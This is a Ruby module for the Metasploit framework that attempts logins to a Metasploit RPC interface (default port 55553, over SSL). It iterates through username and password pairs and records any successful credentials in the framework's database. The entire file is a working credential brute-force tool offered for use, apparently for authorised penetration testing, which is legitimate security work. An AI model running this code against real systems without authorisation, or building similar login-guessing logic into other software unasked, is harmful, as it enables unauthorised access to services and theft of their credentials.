##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::Tcp
  include Msf::Auxiliary::Report
  include Msf::Auxiliary::AuthBrute
  include Msf::Auxiliary::Scanner

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'Metasploit RPC Interface Login Utility',
        'Description' => %q{
          This module simply attempts to login to a
          Metasploit RPC interface using a specific
          user/pass.
        },
        'Author' => [ 'Vlatko Kosturjak <kost[at]linux.hr>' ],
        'License' => MSF_LICENSE,
        'Notes' => {
          'Reliability' => UNKNOWN_RELIABILITY,
          'Stability' => UNKNOWN_STABILITY,
          'SideEffects' => UNKNOWN_SIDE_EFFECTS
        }
      )
    )

    register_options(
      [
        Opt::RPORT(55553),
        OptString.new('USERNAME', [true, "A specific username to authenticate as. Default is msf", "msf"]),
        OptBool.new('BLANK_PASSWORDS', [false, "Try blank passwords for all users", false]),
        OptBool.new('SSL', [ true, "Negotiate SSL for outgoing connections", true])
      ]
    )

    register_autofilter_ports([3790])
  end

  def run_host(ip)
    begin
      @rpc = Msf::RPC::Client.new(
        :host => rhost,
        :port => rport,
        :ssl => ssl
      )
    rescue ::Interrupt
      raise $!
    rescue => e
      vprint_error("Cannot create RPC client : #{e}")
      return
    end

    @connection_error_reported = false
    each_user_pass do |user, pass|
      do_login(user, pass)
    end
  end

  def report_cred(opts)
    service_data = {
      address: opts[:ip],
      port: opts[:port],
      service_name: opts[:service_name],
      protocol: 'tcp',
      workspace_id: myworkspace_id
    }

    credential_data = {
      origin_type: :service,
      module_fullname: fullname,
      username: opts[:user],
      private_data: opts[:password],
      private_type: :password
    }.merge(service_data)

    login_data = {
      last_attempted_at: Time.now,
      core: create_credential(credential_data),
      status: Metasploit::Model::Login::Status::SUCCESSFUL,
      proof: opts[:proof]
    }.merge(service_data)

    create_credential_login(login_data)
  end

  def do_login(user = 'msf', pass = 'msf')
    vprint_status("Trying username:'#{user}' with password:'#{pass}'")
    begin
      res = @rpc.login(user, pass)
      if res
        print_good("SUCCESSFUL LOGIN. '#{user}' : '#{pass}'")
        report_cred(
          ip: rhost,
          port: rport,
          service_name: 'msf-rpc',
          user: user,
          password: pass
        )
        return :next_user
      end
    rescue Rex::ConnectionRefused => e
      print_error("Connection refused : #{e}")
      return :abort
    rescue Rex::ConnectionError, EOFError, Timeout::Error, Errno::ECONNRESET => e
      msg = "Connection failed during login: #{e.class}: #{e}"
      if @connection_error_reported
        vprint_error(msg)
      else
        print_error(msg)
        @connection_error_reported = true
      end
      return :connection_error
    rescue Msf::RPC::ServerException => e
      vprint_status("Bad login: #{e.error_message}")
      return :skip_pass
    rescue StandardError => e
      vprint_status("Bad login: #{e.message}")
      return :skip_pass
    end
  ensure
    @rpc.close
  end
end
